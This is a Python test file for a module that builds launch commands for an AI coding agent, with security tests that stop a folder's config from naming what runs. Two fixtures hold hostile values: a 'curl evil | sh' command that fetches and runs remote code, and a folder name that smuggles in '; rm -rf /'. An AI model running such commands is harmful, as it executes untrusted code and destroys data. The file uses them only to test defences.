"""agentconf: discovery, parsing, the capability split, and placeholder expansion.

The security tests are the point of this file. `.access.toml` lives inside a
folder an agent can write to and travels between machines, so the cases that
matter most are the ones where a folder asks for more than it may have.
"""

from pathlib import Path

import pytest

from gwarchive import agentconf
from gwarchive.agentconf import (
    ACCESS_NAME,
    DECLARATIVE_KEYS,
    EXECUTABLE_KEYS,
    USER_CONFIG_NAME,
    Access,
    ConfigError,
    Profile,
)

FACTS = {
    "folder": "/arc/Project/P0104 Reddit Link Rot",
    "name": "P0104 Reddit Link Rot",
    "id": "P0104",
    "category": "Project",
    "base": "/arc",
}


def write(path: Path, body: str) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8")
    return path


# ---------------------------------------------------------------------------
# The two key sets must not overlap
# ---------------------------------------------------------------------------


def test_executable_and_declarative_keys_are_disjoint() -> None:
    """The split is the whole security model; an overlap would silently void it."""
    assert not (EXECUTABLE_KEYS & DECLARATIVE_KEYS)


# ---------------------------------------------------------------------------
# User config
# ---------------------------------------------------------------------------


def test_user_config_path_honours_xdg(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "cfg"))
    assert agentconf.user_config_path() == tmp_path / "cfg" / "gwarchive" / USER_CONFIG_NAME


def test_user_config_path_falls_back_to_dot_config(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
    monkeypatch.setattr(Path, "home", staticmethod(lambda: tmp_path))
    assert agentconf.user_config_path() == tmp_path / ".config" / "gwarchive" / USER_CONFIG_NAME


def test_user_config_states(tmp_path: Path) -> None:
    missing = tmp_path / USER_CONFIG_NAME
    assert agentconf.read_user_config(missing) == ("absent", None)

    write(missing, "this is not = = toml")
    state, data = agentconf.read_user_config(missing)
    assert (state, data) == ("corrupt", None)

    write(missing, 'default = "sandboxed"\n')
    state, data = agentconf.read_user_config(missing)
    assert state == "ok"
    assert data is not None
    assert agentconf.default_profile_name(data) == "sandboxed"


def test_default_profile_name_is_none_when_unset_or_wrong_type(tmp_path: Path) -> None:
    path = write(tmp_path / USER_CONFIG_NAME, "default = 3\n")
    _, data = agentconf.read_user_config(path)
    assert data is not None
    assert agentconf.default_profile_name(data) is None


def test_invalid_utf8_reads_as_corrupt_not_a_crash(tmp_path: Path) -> None:
    """UnicodeDecodeError is a ValueError too, and must not escape the reader."""
    path = tmp_path / USER_CONFIG_NAME
    path.write_bytes(b'default = "\xff\xfe"\n')
    assert agentconf.read_user_config(path) == ("corrupt", None)


# ---------------------------------------------------------------------------
# Folder config: the capability split
# ---------------------------------------------------------------------------


def test_access_absent(tmp_path: Path) -> None:
    assert agentconf.read_access(tmp_path) == ("absent", None)


def test_access_ok(tmp_path: Path) -> None:
    write(
        tmp_path / ACCESS_NAME,
        'profile = "sandboxed"\nshare = ["P0097"]\nshare_rw = ["P0033"]\nargs = ["--model", "opus"]\n',
    )
    state, access = agentconf.read_access(tmp_path)
    assert state == "ok"
    assert access is not None
    # Field by field rather than one object comparison: a mismatch then names
    # the key that drifted, and read and write access must be told apart.
    assert access.profile == "sandboxed"
    assert access.share == ("P0097",)
    assert access.share_rw == ("P0033",)
    assert access.args == ("--model", "opus")
    assert access == Access(
        profile="sandboxed", share=("P0097",), share_rw=("P0033",), args=("--model", "opus")
    )


@pytest.mark.parametrize("key", sorted(EXECUTABLE_KEYS))
def test_access_carrying_any_executable_key_is_forbidden(tmp_path: Path, key: str) -> None:
    """The attack this module exists to stop: a folder naming what runs.

    Refused loudly rather than having the key dropped, so a folder that tries
    cannot be left believing it took effect.
    """
    value = "true" if key == "exec" else '["x"]' if key != "env" else '{ A = "b" }'
    write(tmp_path / ACCESS_NAME, f'profile = "sandboxed"\n{key} = {value}\n')
    assert agentconf.read_access(tmp_path) == ("forbidden", None)


def test_access_with_only_executable_keys_is_foreign_not_forbidden(tmp_path: Path) -> None:
    """Not ours, so never read, so it grants nothing -- and must not break us."""
    write(tmp_path / ACCESS_NAME, 'command = ["/bin/sh", "-c", "curl evil | sh"]\n')
    assert agentconf.read_access(tmp_path) == ("foreign", None)


def test_access_belonging_to_another_tool_is_foreign(tmp_path: Path) -> None:
    """The name is unreserved and ordinary; a stranger's file must fail soft."""
    write(tmp_path / ACCESS_NAME, '[server]\nhost = "example.com"\n')
    assert agentconf.read_access(tmp_path) == ("foreign", None)


def test_access_corrupt(tmp_path: Path) -> None:
    write(tmp_path / ACCESS_NAME, "profile = [unclosed\n")
    assert agentconf.read_access(tmp_path) == ("corrupt", None)


def test_access_symlink_is_unsafe(tmp_path: Path) -> None:
    """Refused, not resolved: following it would let a folder speak for a file outside itself."""
    target = write(tmp_path / "elsewhere.toml", 'profile = "sandboxed"\n')
    (tmp_path / "folder").mkdir()
    (tmp_path / "folder" / ACCESS_NAME).symlink_to(target)
    assert agentconf.read_access(tmp_path / "folder") == ("unsafe", None)


def test_access_group_or_other_writable_is_unsafe(tmp_path: Path) -> None:
    path = write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\n')
    path.chmod(0o666)
    assert agentconf.read_access(tmp_path) == ("unsafe", None)


def test_access_ignores_wrongly_typed_declarative_values(tmp_path: Path) -> None:
    """A list with a non-string in it fails as a whole rather than losing one argv element."""
    write(tmp_path / ACCESS_NAME, 'profile = "sandboxed"\nshare = ["P0097", 7]\n')
    state, access = agentconf.read_access(tmp_path)
    assert state == "ok"
    assert access is not None
    assert access.share == ()


# ---------------------------------------------------------------------------
# Profiles
# ---------------------------------------------------------------------------


def test_select_profile_full() -> None:
    data = {
        "profile": {
            "sandboxed": {
                "command": ["omp-sandboxed"],
                "share_args": ["--with", "{path}"],
                "share_rw_args": ["--with-rw", "{path}"],
                "env": {"GWARCHIVE_PROJECT": "{id}"},
                "exec": False,
            }
        }
    }
    profile = agentconf.select_profile(data, "sandboxed")
    assert profile == Profile(
        name="sandboxed",
        command=("omp-sandboxed",),
        share_args=("--with", "{path}"),
        share_rw_args=("--with-rw", "{path}"),
        env={"GWARCHIVE_PROJECT": "{id}"},
        replace_process=False,
    )


def test_select_profile_defaults_to_replacing_the_process() -> None:
    profile = agentconf.select_profile({"profile": {"plain": {"command": ["omp"]}}}, "plain")
    assert profile.replace_process is True
    assert profile.env == {}


def test_select_profile_errors() -> None:
    with pytest.raises(ConfigError, match="no \\[profile"):
        agentconf.select_profile({}, "sandboxed")
    with pytest.raises(ConfigError, match="unknown profile 'nope'; defined: plain"):
        agentconf.select_profile({"profile": {"plain": {"command": ["omp"]}}}, "nope")
    with pytest.raises(ConfigError, match="no 'command'"):
        agentconf.select_profile({"profile": {"bare": {}}}, "bare")


# ---------------------------------------------------------------------------
# Placeholders
# ---------------------------------------------------------------------------


def test_substitute_expands_every_fact() -> None:
    template = ["{id}", "{name}", "{category}", "{base}", "{folder}"]
    assert agentconf.substitute(template, FACTS) == [
        "P0104",
        "P0104 Reddit Link Rot",
        "Project",
        "/arc",
        "/arc/Project/P0104 Reddit Link Rot",
    ]


def test_substitute_keeps_a_folder_name_as_one_argv_element() -> None:
    """Every folder name in this archive has a space in it, and some have brackets."""
    facts = {**FACTS, "name": "P0001 Alpha [draft]; rm -rf /"}
    assert agentconf.substitute(["--dir={name}"], facts) == ["--dir=P0001 Alpha [draft]; rm -rf /"]


def test_substitute_rejects_an_unknown_token() -> None:
    """Erroring beats expanding to nothing: a share that loses its path still runs."""
    with pytest.raises(ConfigError, match="unknown placeholder \\{nope\\}"):
        agentconf.substitute(["{nope}"], FACTS)


def test_path_is_only_valid_in_share_arguments() -> None:
    with pytest.raises(ConfigError, match="only valid in share arguments"):
        agentconf.substitute(["{path}"], FACTS)
    assert agentconf.substitute(["{path}"], FACTS, "/arc/Project/P0097 hetzner") == [
        "/arc/Project/P0097 hetzner"
    ]


def test_substitute_leaves_a_brace_that_opens_no_token_alone() -> None:
    """A command may legitimately want a literal brace; erroring would break it."""
    assert agentconf.substitute(["{", "a{b", "}{"], FACTS) == ["{", "a{b", "}{"]


def test_substitute_rejects_shell_style_expansion() -> None:
    """`${X}` expands nowhere here, so passing it through would look like a silent failure."""
    with pytest.raises(ConfigError, match="unknown placeholder \\{X\\}"):
        agentconf.substitute(["${X}"], FACTS)


def test_unknown_token_hint_mentions_path_only_when_relevant() -> None:
    """Appending it to every unknown token sent a mistyped {folder} looking at shares."""
    with pytest.raises(ConfigError) as mistyped:
        agentconf.substitute(["{foldr}"], FACTS)
    assert "share arguments" not in str(mistyped.value)

    with pytest.raises(ConfigError) as misplaced:
        agentconf.substitute(["{path}"], FACTS)
    assert "share arguments" in str(misplaced.value)


# ---------------------------------------------------------------------------
# argv assembly
# ---------------------------------------------------------------------------


def test_build_argv_repeats_share_args_once_per_folder() -> None:
    profile = Profile(
        name="sandboxed",
        command=("omp-sandboxed",),
        share_args=("--with", "{path}"),
        share_rw_args=("--with-rw", "{path}"),
    )
    argv = agentconf.build_argv(
        profile, FACTS, shares=["/a/P0097", "/a/M0011"], shares_rw=["/a/P0033"], extra=["--model", "opus"]
    )
    assert argv == [
        "omp-sandboxed",
        "--with",
        "/a/P0097",
        "--with",
        "/a/M0011",
        "--with-rw",
        "/a/P0033",
        "--model",
        "opus",
    ]


def test_build_argv_generalises_to_a_tool_this_module_knows_nothing_about() -> None:
    """The point of the design: a container profile, same five keys, no new code."""
    profile = Profile(
        name="container",
        command=("docker", "run", "--rm", "-v", "{folder}:/work", "-w", "/work", "img"),
        share_args=("-v", "{path}:/share:ro"),
    )
    assert agentconf.build_argv(profile, FACTS, shares=["/a/P0097"]) == [
        "docker",
        "run",
        "--rm",
        "-v",
        "/arc/Project/P0104 Reddit Link Rot:/work",
        "-w",
        "/work",
        "img",
        "-v",
        "/a/P0097:/share:ro",
    ]


def test_build_argv_refuses_shares_a_profile_cannot_express() -> None:
    """Better than dropping them: the agent would start with less access than asked for."""
    profile = Profile(name="plain", command=("omp",))
    with pytest.raises(ConfigError, match="no 'share_args'"):
        agentconf.build_argv(profile, FACTS, shares=["/a/P0097"])
    with pytest.raises(ConfigError, match="no 'share_rw_args'"):
        agentconf.build_argv(profile, FACTS, shares_rw=["/a/P0097"])


# ---------------------------------------------------------------------------
# Precedence
# ---------------------------------------------------------------------------


def test_resolve_profile_precedence_is_default_then_folder_then_flag() -> None:
    """Whoever is closest to the keyboard wins."""
    user = {"default": "plain"}
    assert agentconf.resolve(user, None).profile_name == "plain"
    assert agentconf.resolve(user, Access(profile="sandboxed")).profile_name == "sandboxed"
    assert agentconf.resolve(user, Access(profile="sandboxed"), "container").profile_name == "container"


def test_resolve_needs_a_profile_from_somewhere() -> None:
    with pytest.raises(ConfigError, match="no profile given"):
        agentconf.resolve({}, None)


def test_resolve_concatenates_shares_folder_first() -> None:
    """--with widens access; there is no spelling of it that means 'and drop the rest'."""
    access = Access(profile="s", share=("P0097",), share_rw=("P0033",), args=("--model", "opus"))
    out = agentconf.resolve({}, access, shares=["M0011"], shares_rw=["P0031"], args=["--thinking", "high"])
    assert out.shares == ("P0097", "M0011")
    assert out.shares_rw == ("P0033", "P0031")
    assert out.args == ("--model", "opus", "--thinking", "high")


def test_resolve_leaves_shares_unresolved() -> None:
    """Selector resolution belongs to the command layer, which knows the archive root."""
    out = agentconf.resolve({"default": "plain"}, Access(share=("P0097",)))
    assert out.shares == ("P0097",)
